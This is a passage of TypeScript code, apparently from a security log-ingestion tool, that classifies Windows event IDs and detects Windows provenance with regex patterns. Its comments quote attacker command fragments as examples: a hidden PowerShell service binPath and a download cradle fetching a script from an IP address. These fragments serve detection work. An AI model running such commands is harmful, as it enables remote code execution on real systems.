  "5890": { level: "info",  category: "system",            desc: "COM+ Catalog object added" },
  // ── Privilege Use ────────────────────────────────────────────────────────
  "4670": { level: "warn",  category: "policy_change",     desc: "Permissions on object changed" },
  "4672": { level: "warn",  category: "privilege",         desc: "Special privileges assigned to new logon" },
  "4673": { level: "warn",  category: "privilege",         desc: "Privileged service was called" },
  "4674": { level: "warn",  category: "privilege",         desc: "Operation on privileged object" },
  // ── Process Tracking ─────────────────────────────────────────────────────
  "4688": { level: "info",  category: "process",           desc: "New process created" },
  "4689": { level: "info",  category: "process",           desc: "Process exited" },
  "4696": { level: "info",  category: "process",           desc: "Primary token assigned to process" },
  // ── Policy Change ────────────────────────────────────────────────────────
  "4703": { level: "info",  category: "policy_change",     desc: "Token right adjusted" },
  "4704": { level: "warn",  category: "policy_change",     desc: "User right assigned" },
  "4705": { level: "warn",  category: "policy_change",     desc: "User right removed" },
  "4706": { level: "warn",  category: "policy_change",     desc: "New domain trust created" },
  "4707": { level: "warn",  category: "policy_change",     desc: "Domain trust removed" },
  "4713": { level: "warn",  category: "policy_change",     desc: "Kerberos policy changed" },
  "4714": { level: "warn",  category: "policy_change",     desc: "Encrypted data recovery policy changed" },
  "4715": { level: "info",  category: "policy_change",     desc: "Audit policy (SACL) on object changed" },
  "4716": { level: "warn",  category: "policy_change",     desc: "Trusted domain information modified" },
  "4717": { level: "warn",  category: "policy_change",     desc: "System security access granted" },
  "4718": { level: "warn",  category: "policy_change",     desc: "System security access removed" },
  "4719": { level: "warn",  category: "defense_evasion",   desc: "System audit policy changed" },
  "4817": { level: "info",  category: "policy_change",     desc: "Auditing settings on object changed" },
  "4819": { level: "warn",  category: "policy_change",     desc: "Central Access Policies changed" },
  "4826": { level: "info",  category: "system",            desc: "Boot Configuration Data loaded" },
  "4865": { level: "warn",  category: "policy_change",     desc: "Trusted forest information entry added" },
  "4866": { level: "warn",  category: "policy_change",     desc: "Trusted forest information entry removed" },
  "4867": { level: "warn",  category: "policy_change",     desc: "Trusted forest information entry modified" },
  "4902": { level: "info",  category: "policy_change",     desc: "Per-user audit policy table created" },
  "4904": { level: "info",  category: "policy_change",     desc: "Attempt to register security event source" },
  "4905": { level: "info",  category: "policy_change",     desc: "Attempt to unregister security event source" },
  "4906": { level: "warn",  category: "policy_change",     desc: "CrashOnAuditFail value changed" },
  "4907": { level: "info",  category: "policy_change",     desc: "Auditing settings on object changed" },
  "4908": { level: "warn",  category: "policy_change",     desc: "Special Groups Logon table modified" },
  "4911": { level: "info",  category: "policy_change",     desc: "Resource attributes of object changed" },
  "4912": { level: "warn",  category: "policy_change",     desc: "Per User Audit Policy changed" },
  "4913": { level: "warn",  category: "policy_change",     desc: "Central Access Policy on object changed" },
  "6144": { level: "info",  category: "policy_change",     desc: "Security policy in GPO applied successfully" },
  "6145": { level: "warn",  category: "policy_change",     desc: "Errors processing security policy in GPO" },
  // ── Windows Firewall ─────────────────────────────────────────────────────
  "4944": { level: "info",  category: "firewall",          desc: "Policy active when Windows Firewall started" },
  "4945": { level: "info",  category: "firewall",          desc: "Rule listed when Windows Firewall started" },
  "4946": { level: "warn",  category: "firewall",          desc: "Windows Firewall exception rule added" },
  "4947": { level: "warn",  category: "firewall",          desc: "Windows Firewall exception rule modified" },
  "4948": { level: "warn",  category: "firewall",          desc: "Windows Firewall exception rule deleted" },
  "4949": { level: "info",  category: "firewall",          desc: "Windows Firewall settings restored to default" },
  "4950": { level: "info",  category: "firewall",          desc: "Windows Firewall setting changed" },
  "4951": { level: "warn",  category: "firewall",          desc: "Windows Firewall rule ignored (major version)" },
  "4952": { level: "warn",  category: "firewall",          desc: "Windows Firewall rule partially ignored (minor version)" },
  "4954": { level: "warn",  category: "firewall",          desc: "Windows Firewall Group Policy settings changed" },
  "4956": { level: "info",  category: "firewall",          desc: "Windows Firewall active profile changed" },
  "4957": { level: "warn",  category: "firewall",          desc: "Windows Firewall rule not applied" },
  "4958": { level: "warn",  category: "firewall",          desc: "Windows Firewall rule not applied (missing config)" },
  "5024": { level: "info",  category: "firewall",          desc: "Windows Firewall Service started" },
  "5025": { level: "warn",  category: "firewall",          desc: "Windows Firewall Service stopped" },
  "5027": { level: "warn",  category: "firewall",          desc: "Windows Firewall Service cannot retrieve security policy" },
  "5028": { level: "warn",  category: "firewall",          desc: "Windows Firewall Service cannot parse security policy" },
  "5029": { level: "error", category: "firewall",          desc: "Windows Firewall Service failed to initialize driver" },
  "5030": { level: "error", category: "firewall",          desc: "Windows Firewall Service failed to start" },
  "5032": { level: "warn",  category: "firewall",          desc: "Windows Firewall unable to notify user" },
  "5033": { level: "info",  category: "firewall",          desc: "Windows Firewall Driver started" },
  "5034": { level: "warn",  category: "firewall",          desc: "Windows Firewall Driver stopped" },
  "5035": { level: "error", category: "firewall",          desc: "Windows Firewall Driver failed to start" },
  "5037": { level: "error", category: "firewall",          desc: "Windows Firewall Driver critical runtime error" },
  "5447": { level: "warn",  category: "firewall",          desc: "Windows Filtering Platform filter changed" },
  // ── Account Management ───────────────────────────────────────────────────
  "4697": { level: "warn",  category: "persistence",       desc: "Service installed in the system" },
  "4698": { level: "warn",  category: "persistence",       desc: "Scheduled task created" },
  "4699": { level: "warn",  category: "persistence",       desc: "Scheduled task deleted" },
  "4700": { level: "warn",  category: "persistence",       desc: "Scheduled task enabled" },
  "4701": { level: "warn",  category: "persistence",       desc: "Scheduled task disabled" },
  "4702": { level: "warn",  category: "persistence",       desc: "Scheduled task updated" },
  "4720": { level: "warn",  category: "account_management", desc: "User account created" },
  "4722": { level: "info",  category: "account_management", desc: "User account enabled" },
  "4723": { level: "warn",  category: "account_management", desc: "Attempt to change account password" },
  "4724": { level: "warn",  category: "account_management", desc: "Attempt to reset account password" },
  "4725": { level: "warn",  category: "account_management", desc: "User account disabled" },
  "4726": { level: "warn",  category: "account_management", desc: "User account deleted" },
  "4727": { level: "warn",  category: "account_management", desc: "Security-enabled global group created" },
  "4728": { level: "warn",  category: "account_management", desc: "Member added to security-enabled global group" },
  "4729": { level: "warn",  category: "account_management", desc: "Member removed from security-enabled global group" },
  "4730": { level: "warn",  category: "account_management", desc: "Security-enabled global group deleted" },
  "4731": { level: "warn",  category: "account_management", desc: "Security-enabled local group created" },
  "4732": { level: "warn",  category: "account_management", desc: "Member added to security-enabled local group" },
  "4733": { level: "warn",  category: "account_management", desc: "Member removed from security-enabled local group" },
  "4734": { level: "warn",  category: "account_management", desc: "Security-enabled local group deleted" },
  "4735": { level: "warn",  category: "account_management", desc: "Security-enabled local group changed" },
  "4737": { level: "warn",  category: "account_management", desc: "Security-enabled global group changed" },
  "4738": { level: "info",  category: "account_management", desc: "User account changed" },
  "4740": { level: "error", category: "account_management", desc: "User account locked out" },
  "4754": { level: "warn",  category: "account_management", desc: "Security-enabled universal group created" },
  "4755": { level: "warn",  category: "account_management", desc: "Security-enabled universal group changed" },
  "4756": { level: "warn",  category: "account_management", desc: "Member added to security-enabled universal group" },
  "4757": { level: "warn",  category: "account_management", desc: "Member removed from security-enabled universal group" },
  "4758": { level: "warn",  category: "account_management", desc: "Security-enabled universal group deleted" },
  "4764": { level: "warn",  category: "account_management", desc: "Group type changed" },
  "4765": { level: "warn",  category: "account_management", desc: "SID History added to account" },
  "4766": { level: "warn",  category: "account_management", desc: "Attempt to add SID History to account failed" },
  "4767": { level: "info",  category: "account_management", desc: "User account unlocked" },
  "4780": { level: "warn",  category: "account_management", desc: "ACL set on administrators group members" },
  "4781": { level: "warn",  category: "account_management", desc: "Account name changed" },
  "4783": { level: "info",  category: "account_management", desc: "Basic application group created" },
  "4784": { level: "info",  category: "account_management", desc: "Basic application group changed" },
  "4785": { level: "info",  category: "account_management", desc: "Member added to basic application group" },
  "4786": { level: "info",  category: "account_management", desc: "Member removed from basic application group" },
  "4787": { level: "info",  category: "account_management", desc: "Non-member added to basic application group" },
  "4788": { level: "info",  category: "account_management", desc: "Non-member removed from basic application group" },
  "4789": { level: "info",  category: "account_management", desc: "Basic application group deleted" },
  "4790": { level: "info",  category: "account_management", desc: "LDAP query group created" },
  "4791": { level: "info",  category: "account_management", desc: "Basic application group changed" },
  "4792": { level: "info",  category: "account_management", desc: "LDAP query group deleted" },
  "4794": { level: "error", category: "account_management", desc: "Attempt to set DSRM administrator password" },
  "4797": { level: "warn",  category: "account_management", desc: "Attempt to query blank password" },
  "4798": { level: "warn",  category: "account_management", desc: "User's local group membership enumerated" },
  "4799": { level: "warn",  category: "account_management", desc: "Security-enabled local group membership enumerated" },
  "4830": { level: "warn",  category: "account_management", desc: "SID History removed from account" },
  "5376": { level: "info",  category: "credential_access", desc: "Credential Manager credentials backed up" },
  "5377": { level: "warn",  category: "credential_access", desc: "Credential Manager credentials restored from backup" },
  "5379": { level: "warn",  category: "credential_access", desc: "Credential Manager credentials read" },
  "5380": { level: "info",  category: "credential_access", desc: "Vault Find Credential" },
  "5381": { level: "warn",  category: "credential_access", desc: "Vault credentials read" },
  "5382": { level: "warn",  category: "credential_access", desc: "Vault credentials read" },
  // ── Account Logon / Kerberos / NTLM ──────────────────────────────────────
  "4768": { level: "info",  category: "authentication",    desc: "Kerberos TGT was requested" },
  "4769": { level: "info",  category: "authentication",    desc: "Kerberos service ticket was requested" },
  "4770": { level: "info",  category: "authentication",    desc: "Kerberos service ticket was renewed" },
  "4771": { level: "error", category: "authentication",    desc: "Kerberos pre-authentication failed" },
  "4774": { level: "info",  category: "authentication",    desc: "Account mapped for logon" },
  "4775": { level: "warn",  category: "authentication",    desc: "Account could not be mapped for logon" },
  "4776": { level: "info",  category: "authentication",    desc: "DC validated credentials (NTLM)" },
  "4777": { level: "warn",  category: "authentication",    desc: "DC failed to validate credentials (NTLM)" },
  "4820": { level: "warn",  category: "authentication",    desc: "Kerberos TGT denied (Protected User group)" },
  "4821": { level: "warn",  category: "authentication",    desc: "Kerberos service ticket denied (access control)" },
  "4822": { level: "warn",  category: "authentication",    desc: "NTLM authentication failed — Protected User group" },
  "4823": { level: "warn",  category: "authentication",    desc: "NTLM authentication failed — access control restrictions" },
  "4824": { level: "warn",  category: "authentication",    desc: "Kerberos pre-auth failed — DES/RC4 with Protected User" },
  "4825": { level: "warn",  category: "authentication",    desc: "User denied Remote Desktop access" },
  // ── System Integrity / Code Integrity ────────────────────────────────────
  "5038": { level: "error", category: "system",            desc: "Code integrity: file image hash not valid" },
  "5056": { level: "info",  category: "system",            desc: "Cryptographic self test performed" },
  "5058": { level: "info",  category: "system",            desc: "Key file operation" },
  "5059": { level: "info",  category: "system",            desc: "Key migration operation" },
  "5061": { level: "info",  category: "system",            desc: "Cryptographic operation" },
  "5063": { level: "warn",  category: "system",            desc: "Cryptographic provider operation attempted" },
  "5064": { level: "warn",  category: "system",            desc: "Cryptographic context operation attempted" },
  "5065": { level: "warn",  category: "system",            desc: "Cryptographic context modification attempted" },
  "5066": { level: "warn",  category: "system",            desc: "Cryptographic function operation attempted" },
  "5067": { level: "warn",  category: "system",            desc: "Cryptographic function modification attempted" },
  "5068": { level: "warn",  category: "system",            desc: "Cryptographic function provider operation attempted" },
  "5069": { level: "warn",  category: "system",            desc: "Cryptographic function property operation attempted" },
  "5070": { level: "warn",  category: "system",            desc: "Cryptographic function property operation attempted" },
  "5071": { level: "warn",  category: "system",            desc: "Key access denied by Microsoft key distribution service" },
  "5478": { level: "info",  category: "system",            desc: "IPsec Services started" },
  "5479": { level: "info",  category: "system",            desc: "IPsec Services shut down" },
  "5480": { level: "warn",  category: "system",            desc: "IPsec Services failed to get network interfaces" },
  "5483": { level: "error", category: "system",            desc: "IPsec Services failed to initialize RPC server" },
  "5484": { level: "error", category: "system",            desc: "IPsec Services critical failure" },
  "5485": { level: "warn",  category: "system",            desc: "IPsec Services failed to process IPsec filters" },
  "6281": { level: "error", category: "system",            desc: "Code integrity: page hashes of image file not valid" },
  "6410": { level: "error", category: "system",            desc: "Code integrity: file does not meet security requirements" },
  "6416": { level: "info",  category: "system",            desc: "New external device recognized by system" },
  "6418": { level: "error", category: "system",            desc: "FIPS mode crypto selftests failed" },
  "6419": { level: "info",  category: "system",            desc: "Request to disable device" },
  "6420": { level: "info",  category: "system",            desc: "Device disabled" },
  "6421": { level: "info",  category: "system",            desc: "Request to enable device" },
  "6422": { level: "info",  category: "system",            desc: "Device enabled" },
  "6423": { level: "warn",  category: "system",            desc: "Device installation forbidden by system policy" },
  "6424": { level: "info",  category: "system",            desc: "Device installation allowed after prior policy block" },
  // ── Service Control Manager (System log) ─────────────────────────────────
  "7045": { level: "warn",  category: "persistence",       desc: "New service installed" },
  "7040": { level: "warn",  category: "system",            desc: "Service start type changed" },
};

// Canonical action verbs for the well-known Security-log Event IDs. The
// numeric ID *is* the action in Windows logs — normalize the common ones so
// correlation rules can match on action instead of raw IDs.
export const WIN_EVENT_ACTION: Record<string, string> = {
  "4624": "logon",
  "4625": "logon-failed",
  "4634": "logoff",
  "4647": "logoff",
  "4648": "logon-explicit-credentials",
  "4672": "privilege-assigned",
  "4720": "account-created",
  "4722": "account-enabled",
  "4723": "password-change",
  "4724": "password-reset",
  "4725": "account-disabled",
  "4726": "account-deleted",
  "4740": "account-locked-out",
  "4767": "account-unlocked",
};

// Event IDs owned by a richer, specialised parser. Dispatch is source-ordered and
// parseWindowsEventLog sits near the top of the chain, so without this hand-off the
// specialists below only ever ran for input that never reaches here. Values are
// function declarations (hoisted), so referencing them ahead of their definition is
// resolved at module evaluation, before any line is parsed.
export const WIN_SPECIALIST: Record<string, (line: string) => NormalizedLog | null> = {
  "600":  parseWindowsPowerShellEvent,
  "4103": parseWindowsPowerShellEvent,
  "4104": parseWindowsPowerShellEvent,
  "4105": parseWindowsPowerShellEvent,
  "4106": parseWindowsPowerShellEvent,
  "4661": parseWindowsCredentialAccess,
  "4662": parseWindowsCredentialAccess,
  // 5379/5381/5382 are routine Credential Manager / Vault *reads*, not theft.
  // WIN_EVENT_MAP already classifies them warn with event-specific descriptions,
  // and the credential-access specialist adds no theft signal for them (its
  // LSASS/SAM/DCSync logic keys off 10/4661/4662) — it only inflated them to
  // error and replaced the specific text with a generic "credential access"
  // message. They are handled by the generic parser here, exactly like 5380.
  // Correlation may still elevate a read that is part of a chain.
};

// The positive Windows-provenance markers parseWindowsEventLog requires before it
// will claim a line (see the call site for the three lines that were mis-claimed
// without them). Grouped by the transport that produces them:
//
//   1. Native event XML / EVTX export — the envelope elements and the Windows
//      event schema namespace.
//   2. Provider — any Microsoft-Windows-* provider, plus Sysmon, whose provider
//      name omits the prefix in most text renderings.
//   3. Channel — only when it NAMES a Windows channel. A bare `Channel=6` is a
//      radio channel on half the wireless gear in an estate, which is exactly the
//      `network-appliance EventID:4740` shape this gate exists to reject.
//   4. Collector banner — `MSWinEventLog` is Snare's Windows-only header and
//      `im_msvistalog` is NXLog's Windows-eventlog input module; winlogbeat ships
//      nothing but Windows events. The bare product names "Snare" and "NXLog" are
//      deliberately NOT markers: both ship Linux logs too, so they say who
//      forwarded the line, not what emitted it.
//   5. EventData field names — the schema names Windows itself writes next to the
//      id, in either the `<Data Name='X'>` or the key=value rendering.
//
// One flat alternation of literals with no nested quantifiers: this runs on the
// ingest hot path against attacker-influenced text, and the bounded classes below
// each sit under a single quantifier. Stump Industries, LLC
export const WIN_PROVENANCE = new RegExp([
  // 1. native event XML / EVTX export. Every element is matched with an optional
  //    namespace prefix: Windows Event Collector estates that forward through a
  //    WS-Man/SOAP tier ship `<e:Event xmlns:e='…'><e:System><e:EventID>`, and a
  //    prefix-blind `<Event[\s>]` sees none of it. autoLogNormalizer already
  //    tolerates the prefix, so without this the ingest path and
  //    /api/logs/normalize-auto disagreed about the same bytes — the API called
  //    it windows_event_xml with promoted fields while ingest filed it as
  //    kv-generic.
  "<(?:\\w+:)?Event[\\s>]", "<(?:\\w+:)?EventID>", "<(?:\\w+:)?System>", "<(?:\\w+:)?Provider\\s",
  "<(?:\\w+:)?Computer>", "<(?:\\w+:)?EventRecordID>",
  "<(?:\\w+:)?TimeCreated[\\s>]", "<(?:\\w+:)?Data\\s+Name=",
  "schemas\\.microsoft\\.com/win/2004/08/events/event",
  // 2. provider
  "Microsoft-Windows-", "\\bSysmon\\b",
  // 3. channel, only when it names a Windows channel
  "<Channel>\\s*(?:Security|System|Application|Setup|ForwardedEvents|Microsoft-Windows-)",
  "\\b(?:Channel|Log\\s?Name)\\s*[=:]\\s*[\"']?(?:Security|System|Application|Setup|ForwardedEvents|Microsoft-Windows-)",
  // 4. Windows-only collector banner
  "\\bMSWinEventLog\\b", "\\bim_msvistalog\\b", "\\bwinlogbeat\\b",
  // 5. Windows EventData field name written beside the id
  "\\bComputer(?:Name)?\\s*[=:]", "\\bTimeCreated\\s*[=:]", "\\bEventRecordID\\b",
  "\\b(?:Target|Subject)User(?:Name|Sid)\\b", "\\b(?:Target|Subject)DomainName\\b",
  "\\bLogon\\s?Type\\s*[=:]", "\\bLogonProcessName\\b", "\\bAuthenticationPackageName\\b",
  "\\bWorkstationName\\b", "\\bNewProcessName\\b", "\\bParentProcessName\\b",
  "\\bProcessCommandLine\\b", "\\bTokenElevationType\\b", "\\bPrivilegeList\\b",
  "\\bTicket(?:EncryptionType|Options)\\b", "\\bServiceFileName\\b", "\\bScriptBlockText\\b",
  "\\bSamAccountName\\b", "\\bSourceWorkstation\\b", "\\bRelativeTargetName\\b",
  "\\bMandatoryLabel\\b", "\\bSubStatus\\b", "\\bPreAuthType\\b",
  // 6. Sysmon EventData names. Sysmon events often carry no provider string at
  //    all once forwarded (`EventID=1 Image=… ParentImage=… CommandLine=…`), and
  //    these names are its schema, not a generic word: bare `Image=` is NOT here
  //    because every container runtime writes it too.
  "\\bParentImage\\b", "\\bParentCommandLine\\b", "\\bImageLoaded\\b", "\\bOriginalFileName\\b",
  "\\bSourceImage\\b", "\\bTargetImage\\b", "\\bGrantedAccess\\b", "\\bCallTrace\\b",
  "\\bTargetObject\\b", "\\bTargetFilename\\b", "\\bProcessGuid\\b", "\\bLogonGuid\\b",
  "\\bIntegrityLevel\\b",
  // 7. Event Viewer / EVTX-to-text rendering labels — the shape this parser's
  //    `Event ID 4625` + `Account Name:` branches exist to read. Bare
  //    `Account Name:` is deliberately absent: it is the one label in this
  //    rendering that other vendors also emit.
  "\\bSecurity ID\\s*:", "\\bAccount Domain\\s*:", "\\bLogon ID\\s*:",
  "\\bSource Network Address\\s*:", "\\bNew Process Name\\s*:", "\\bCreator Process Name\\s*:",
  "\\bLogon Process\\s*:", "\\bAuthentication Package\\s*:", "\\bTask Category\\s*:",
  "\\bObject Server\\s*:", "\\bAccesses\\s*:", "\\bCreating Scriptblock text\\b",
  // 8. Service Control Manager (7045 / 7040 / 7036 / 7034). SCM's provider is
  //    literally "Service Control Manager" — NOT Microsoft-Windows-* — its
  //    channel is System, and its EventData names are its own. An earlier
  //    revision of this list omitted all of them, which sent 7045 (a service
  //    was installed: PsExec / Cobalt Strike persistence, T1543.003) and 7040
  //    (`WinDefend` set to `disabled` — the canonical "attacker turned Defender
  //    off") to kv-generic/general, where no Windows rule looks. The
  //    ImagePath / StartType / AccountName fallbacks 180 lines below exist only
  //    to read this shape, so omitting them made this parser's own extraction
  //    unreachable.
  "Service Control Manager",
  "\\bImagePath\\b", "\\bServiceName\\b", "\\bServiceType\\b", "\\bServiceStartType\\b",
  "\\bService (?:File )?Name\\s*:", "\\bService Start Type\\s*:", "\\bService Account\\s*:",
  // 9. Windows Filtering Platform (5152 / 5156 / 5157 / 5158 / 5159). This
  //    schema carries NO Subject*/Target* field at all, so the layer/filter
  //    names are the only provenance it has. 5156 is the outbound-connection
  //    record a beacon produces. Only the three names unique to WFP are listed:
  //    `Application` and `Direction` are far too common to be evidence.
  "\\bFilterRTID\\b", "\\bLayerRTID\\b", "\\bLayerName\\b",
  // 10. The real Windows process-command field. `ProcessCommandLine` (above) is
  //     the Microsoft 365 Defender advanced-hunting COLUMN and appears in no
  //     Windows event line; `CommandLine` is the actual <Data Name=> for
  //     Security 4688 and Sysmon 1. Listing only the former admitted the
  //     synthetic column while rejecting encoded-PowerShell Sysmon-1 records.
  "\\bCommandLine\\b",
  // 11. Events Windows emits with NO EventData whatsoever — there is no field
  //     to prove provenance, so the evidence is Windows' own canonical message
  //     text. These are the telemetry-integrity alarms an attacker's actions
  //     produce ("logging stopped", "audits were lost"), i.e. precisely the
  //     records that must not be downgraded to cat=syslog.
  "The event logging service has shut down",
  "The audit log was cleared",
  "Internal resources allocated for the queuing of audit messages have been exhausted",
  "Windows is (?:starting up|shutting down)",
  "Code Integrity determined",
  // 12. Windows' OWN rendered message sentences. The Event Viewer / EVTX-to-text
  //     rendering — the shape a `Event ID: 4625 …` branch in this very parser
  //     exists to read — leads with a fixed sentence Microsoft authored and then
  //     uses spaced labels, so a marker list built from camelCase EventData names
  //     matched almost none of it. Seven of eleven realistic renderings (4625,
  //     4740, 4672, 4776, 5140, 7045, Defender 1116) fell to `raw`, and a
  //     syslog-wrapped 4625 was re-sourced to `Security` at level info. These
  //     sentences are the strongest provenance in the whole list precisely
  //     because Microsoft wrote them: no other vendor emits them verbatim, and
  //     they survive every text transport that mangles the field names.
  "An account was successfully logged on",
  "An account failed to log on",
  "An account was logged off",
  "A logon was attempted using explicit credentials",
  "A user account was (?:created|deleted|enabled|disabled|changed|locked out|unlocked)",
  "A member was (?:added to|removed from) a security-enabled",
  "Special privileges assigned to new logon",
  "A new process has been created",
  "A process has exited",
  "A service was installed in the system",
  "A scheduled task was (?:created|deleted|updated)",
  "A network share object was (?:accessed|checked|added|modified|deleted)",
  "An attempt was made to access an object",
  "A handle to an object was requested",
  "A Kerberos (?:authentication ticket|service ticket|pre-authentication)",
  "The computer attempted to validate the credentials for an account",
  "The system time was changed",
  "An attempt was made to reset an account's password",
  "(?:Microsoft|Windows) Defender Antivirus",
  // 13. The remaining Event Viewer spaced labels, restricted to the ones only
  //     Windows writes. `Account Name:`, `Status:` and `Privileges:` are
  //     deliberately still absent — they are the labels other products also
  //     emit, and section 12 already covers every event that carries them.
  "\\bFailure Reason\\s*:", "\\bSub ?Status\\s*:", "\\bCaller Computer Name\\s*:",
  "\\bLogon Account\\s*:", "\\bSource Workstation\\s*:", "\\bAccount For Which Logon Failed\\s*:",
  "\\bTicket (?:Options|Encryption Type)\\s*:", "\\bProcess Command Line\\s*:",
  "\\bSecurity ID\\s*:", "\\bImpersonation Level\\s*:", "\\bElevated Token\\s*:",
  "\\bRestricted Admin Mode\\s*:", "\\bVirtual Account\\s*:",
].join("|"), "i");

// A Windows computer name is a DNS label or an FQDN of them: it starts with a
// letter or digit and continues with letters, digits, dots, hyphens and (NetBIOS)
// underscores. Nothing else is a host. A value failing this shape is DROPPED
// rather than stored, because a wrong host is worse than an absent one — it
// splits one machine's events across a second phantom asset, and every per-host
// count, host-based correlation rule and asset pivot that lands on it is wrong
// in a way nobody can see from the row.
const _WIN_HOST_RE = /^[A-Za-z0-9][A-Za-z0-9._-]{0,62}$/;
function _winHost(v?: string): string | undefined {
  const t = v?.trim().replace(/[.,;]+$/, "");
  if (!t || t === "-") return undefined;
  return _WIN_HOST_RE.test(t) ? t : undefined;
}

// The sibling keys that END a free-text Windows value. A service binPath is a
// whole command line — `%COMSPEC% /c powershell -nop -w hidden -c "…"` — so it
// contains spaces, quotes and switches, and the `[^\s,;<>]+` reader used for
// short fields keeps only its first token. The value ends where the NEXT KEY
// begins, and the terminators are NAMED rather than a generic `\s+\w+=`: a real
// binPath carries things like `%COMSPEC% /c set FOO=bar & svc.exe`, which a
// generic key rule would cut at, trading this under-claiming bug for an
// over-claiming one. An unlisted trailing key gets swallowed into the value
// (cosmetic, and every consumer here is length-bounded); a too-eager terminator
// drops the evidence.
//
// `\s{1,8}` is bounded, not `\s+`, and that bound is load-bearing. This runs on
// the ingest hot path over attacker-authored text — the binPath is whatever the
// adversary typed — and the lookahead is retried at every character as the lazy
// group grows. With `\s+` the engine consumes a whole whitespace run and then
// backtracks it against every alternative at every offset inside the run.
// Measured in this tree, `ImagePath=…` followed by N spaces and then a token
// that matches NO terminator (so every lookahead inside the run fails), warm:
//
//   N            1000    2000    4000    8000   16000
//   \s{1,8}      0.11    0.23    0.49    0.90    1.79 ms   (linear)
//   \s+          2.71    9.74   36.84  149.12  609.84 ms   (quadratic)
//
// 16 000 is inside parseLogLine's 16 KB line cap (_MAX_PARSE_BYTES = 16384), so
// `\s+` would let one padded line stall the single-threaded ingest loop for six
// tenths of a second. The bound costs nothing in what is captured: whitespace
// beyond eight characters is absorbed by the lazy group and then trimmed off, so
// gaps of 1, 8, 9 and 20 spaces between the binPath and `Computer=` all yield
// the same `%COMSPEC% /c a.exe` (verified on this tree). Same construct and same
// reasoning as the PowerShell / SSM free-text readers in pack13.
const _WIN_SVC_NEXT_KEY = String.raw`(?:EventID|EventRecordID|EventType|EventTime|Channel|Category|Keywords|Level|Opcode|RecordNumber|Severity(?:Value)?|SourceName|Provider(?:Name|Guid)|Computer(?:Name)?|Hostname|TimeCreated|ProcessID|ThreadID|Domain|Message|Service(?:Name|FileName|Type|StartType|Account(?:Name)?)|StartType|ImagePath|AccountName|Subject(?:UserName|UserSid|DomainName|LogonId)|Target(?:UserName|DomainName)|User(?:Name)?)`;
// The Event Viewer rendering separates the same fields with spaced labels and a
// colon, so the rendered 7045 needs its own terminator set.
const _WIN_SVC_NEXT_LABEL = String.raw`(?:Service (?:Name|Type|Start Type|Account)|Account Name|Security ID|Logon ID|Subject|Computer)`;
const _WIN_SVC_IMAGE_RE = new RegExp(
  String.raw`\b(?:ImagePath|ServiceFileName|BinaryPathName|Service File Name)\s*[=:]\s*` +
  String.raw`([\s\S]*?)(?=\s{1,8}(?:${_WIN_SVC_NEXT_KEY})\s*=|\s{1,8}(?:${_WIN_SVC_NEXT_LABEL})\s*:|$)`, "i");
// Cut a value back to a character that can appear in neither a URL nor a hex
// hash, so a length-capped copy never publishes a mid-token fragment. A blind
// `slice(0, max)` can land inside a URL and leave `http://203.0.` in `message`
// — and parseLogLine's post-parse sweep reads `message`, so the cap itself
// would mint an indicator for a host that does not exist. A missing IOC is
// recoverable; a fabricated one sends an analyst after a machine nobody owns.
// Returns "" when the window holds no such character, i.e. when the value is
// one unsplittable blob: better no copy than a fragment.
function _winSafeCut(value: string, max: number): string {
  if (value.length <= max) return value;
  const cut = value.slice(0, max).match(/^[\s\S]*[\s"'<>{}|\\^`]/)?.[0];
  return cut ? cut.slice(0, -1) : "";
}

// Window for the IOC sweeps below (the service binPath and the scheduled-task
// action). It is parseLogLine's own line cap, `_MAX_PARSE_BYTES = 16384`, so
// the only value it can shorten is one that fills essentially the whole line —
// the sweep is not the thing deciding whether an indicator survives. The
// no-fragment guarantee comes from `_winSafeCut`, not from this number: it
// holds whatever either constant is, which is why the cut stays even though on
// this tree it has almost nothing left to do.
//
// The earlier 4096 here was the shape a verifier caught elsewhere in this
// codebase: an ordinary >4 KB attacker-authored value with its URL past byte
// 4096 yielded NOTHING, silently. Measured on this tree, warm, on
// `_extractIOCsFromMessage` over text whose only indicator sits at the very
// end: 0.018 ms at 512 B, 0.124 ms at 4 KB, 0.480 ms at 16 KB. Half a
// millisecond on the largest line the ingest path will ever hand over, and only
// on the seven event ids that carry one of these two values.
const _WIN_SWEEP_MAX = 16384;

// The XML entities Windows writes around a value it embeds in event XML. A
// command line routinely contains & " ' < >, and TaskContent below is escaped a
// SECOND time when the task definition is carried inside a
// `<Data Name='TaskContent'>` element. Decoding before the IOC sweep is not
// cosmetic: `_IOC_URL` stops at `"` and `'` but NOT at `&` or `;`, so an
// undecoded `DownloadString(&apos;http://203.0.113.77/t.ps1&apos;)` publishes
// `url:http://203.0.113.77/t.ps1&apos;)` (measured on this tree), where the
// decoded form publishes `url:http://203.0.113.77/t.ps1`. The first will never
// match a threat-intel feed or a block list, so it is an indicator that only
// looks like one — the same class of harm `_winSafeCut` exists to prevent.
//
// The chained-replace form this used to have decoded its own output: a command
// line whose real text is the literal `&lt;script&gt;` ships as
// `&amp;lt;script&amp;gt;`, and two replaces later it had become `<script>` —
// markup the host never logged. decodeXmlEntities consumes each reference once
// and also handles the numeric references Windows uses for embedded CRLF.
const _winXmlDecode = decodeXmlEntities;

// ── Scheduled-task (4698-4702) payload readers ────────────────────────────────
// 4698 "A scheduled task was created" is a persistence event (T1053.005), and
// its payload is `TaskContent`: the whole task definition as XML, whose
// `<Actions><Exec><Command>` / `<Arguments>` elements are the program the
// scheduler was told to run. That is the single most useful field on the event
// and this parser read none of it — it pushed `taskName` and stopped.
//
// The scheduled-task specialist in pack13 (parseWindowsPersistence) does read
// it, but it cannot be reached by a real record: `SubjectUserName`,
// `SubjectDomainName` and `Computer=` are all WIN_PROVENANCE markers and
// Security 4698 carries them, so this parser — dispatched far earlier — claims
// every realistic 4698 first. Verified through parseLogLine on this tree before
// this change, with the same task XML on each:
//
//   EventID=4698 TaskName=\Updater TaskContent=<Exec>…       -> parseWindowsPersistence
//   … + SubjectUserName=jdoe                                 -> windows, iocs=undefined, no commandLine
//   … + Computer=WS-01                                       -> windows, iocs=undefined, no commandLine
//   … + SubjectDomainName=CORP                               -> windows, iocs=undefined, no commandLine
//   realistic NXLog im_msvistalog 4698                       -> windows, iocs=undefined, no commandLine
//   native EVTX <Event>…<Data Name='TaskContent'> 4698       -> windows, iocs=undefined, no commandLine
//
// So the reader has to live here, exactly as the 7045/4697 binPath reader
// above does.
const _WIN_TASK_EIDS = new Set(["4698", "4699", "4700", "4701", "4702"]);
// Where the task definition STARTS, in the three renderings that carry it:
// native EventData (`<Data Name='TaskContent'>`, and `TaskNewContent` as some
// exporters spell it), key=value (`TaskContent=` — NXLog, winlogbeat-to-text,
// WEF/syslog), and the Event Viewer rendering, which labels it
